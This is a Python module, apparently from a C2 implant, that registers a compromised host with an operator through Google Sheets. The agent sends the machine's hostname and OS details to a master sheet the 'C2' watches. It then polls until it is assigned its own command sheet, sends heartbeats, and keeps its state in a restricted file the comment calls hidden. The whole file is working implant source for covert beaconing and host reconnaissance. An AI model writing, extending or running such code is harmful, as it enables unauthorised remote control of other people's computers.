"""
Agent registration module
Handles initial registration with master sheet and persistent state
"""
import os
import json
import platform
import socket
from pathlib import Path

import sys
# Setup project imports
from common import import_helper

from common.config import MASTER_SHEET_ID, AGENT_CREDENTIALS, AGENT_STATE_FILE
from common.utils import generate_agent_id, get_timestamp
from common.sheet_manager import MasterSheetManager, AgentSheetManager


class AgentRegistration:
    """Handles agent registration and state persistence"""

    def __init__(self):
        self.state_file = AGENT_STATE_FILE
        self.agent_id = None
        self.sheet_id = None
        self.registered = False

    def load_state(self) -> bool:
        """Load existing agent state from disk"""
        if not os.path.exists(self.state_file):
            return False

        try:
            with open(self.state_file, 'r') as f:
                state = json.load(f)
                self.agent_id = state.get('agent_id')
                self.sheet_id = state.get('sheet_id')
                self.registered = True
                print(f"[+] Loaded existing agent state: {self.agent_id}")
                return True
        except Exception as e:
            print(f"[!] Error loading state: {e}")
            return False

    def save_state(self):
        """Save agent state to disk"""
        state = {
            'agent_id': self.agent_id,
            'sheet_id': self.sheet_id,
            'registered_at': get_timestamp()
        }
        try:
            with open(self.state_file, 'w') as f:
                json.dump(state, f, indent=2)
            # Hide the file on Unix systems
            if platform.system() != 'Windows':
                os.chmod(self.state_file, 0o600)
            print(f"[+] Agent state saved")
        except Exception as e:
            print(f"[!] Error saving state: {e}")

    def get_system_info(self) -> tuple:
        """Gather system information for registration"""
        hostname = socket.gethostname()
        os_info = f"{platform.system()} {platform.release()}"
        return hostname, os_info

    def register(self) -> tuple:
        """
        Register agent with master sheet
        Returns: (agent_id, sheet_id)

        New Flow (Hybrid OAuth/SA):
        1. Agent requests registration in master sheet
        2. C2 sees request → creates sheet (OAuth)
        3. C2 shares sheet with agent's SA
        4. C2 writes sheet_id to master
        5. Agent polls until sheet_id appears
        6. Agent saves state and starts using sheet
        """
        # Check if already registered
        if self.load_state():
            return self.agent_id, self.sheet_id

        print("[*] First run detected - registering with C2...")

        try:
            # Generate unique agent ID
            self.agent_id = generate_agent_id()

            # Get our service account email for sheet sharing
            from common.utils import get_service_account_email
            sa_email = get_service_account_email(AGENT_CREDENTIALS)

            print(f"[*] Agent ID: {self.agent_id[:8]}...")
            print(f"[*] SA Email: {sa_email}")

            # Request registration from C2 (write to master sheet)
            master_manager = MasterSheetManager(AGENT_CREDENTIALS, MASTER_SHEET_ID)

            hostname, os_info = self.get_system_info()
            timestamp = get_timestamp()

            print("[*] Requesting sheet from C2...")
            master_manager.register_agent(
                self.agent_id,
                sa_email,      # C2 will use this to share the sheet
                None,          # sheet_id = None (pending)
                hostname,
                os_info,
                timestamp,
                timestamp,
                'pending'      # Status: pending → C2 will change to 'registered'
            )

            print("[+] Registration request sent to master sheet")
            print("[*] Waiting for C2 to assign a sheet...")

            # Poll master sheet until C2 assigns a sheet_id
            import time
            max_wait = 300  # 5 minutes
            poll_interval = 20  # Increased from 10s to 20s to reduce API calls
            elapsed = 0

            while elapsed < max_wait:
                time.sleep(poll_interval)
                elapsed += poll_interval

                # Check if sheet_id has been assigned
                self.sheet_id = master_manager.get_agent_sheet_id(self.agent_id)

                if self.sheet_id:
                    print(f"[+] C2 assigned sheet: {self.sheet_id}")
                    break

                if elapsed % 15 == 0:  # Progress update every 15s
                    print(f"[*] Still waiting... ({elapsed}s / {max_wait}s)")

            if not self.sheet_id:
                raise TimeoutError(
                    f"C2 did not assign a sheet after {max_wait}s. "
                    "Check if C2 server is running and monitoring registrations."
                )

            # Verify we can access the assigned sheet
            print("[*] Verifying sheet access...")
            agent_manager = AgentSheetManager(AGENT_CREDENTIALS, self.sheet_id)

            # Try to access it (this will fail if not shared properly)
            try:
                agent_manager.send_heartbeat()
                print("[+] Sheet access verified!")
            except Exception as e:
                raise PermissionError(
                    f"Sheet {self.sheet_id} was assigned but not accessible. "
                    f"C2 may not have shared it properly. Error: {e}"
                )

            # Save state
            self.registered = True
            self.save_state()

            print(f"[+] Registration complete!")
            print(f"    Agent ID: {self.agent_id}")
            print(f"    Sheet ID: {self.sheet_id}")
            print(f"    Hostname: {hostname}")
            print(f"    OS: {os_info}")

            return self.agent_id, self.sheet_id

        except Exception as e:
            print(f"[!] Registration failed: {e}")
            raise

    def unregister(self):
        """Remove agent state (for testing/cleanup)"""
        if os.path.exists(self.state_file):
            os.remove(self.state_file)
            print("[+] Agent state removed")
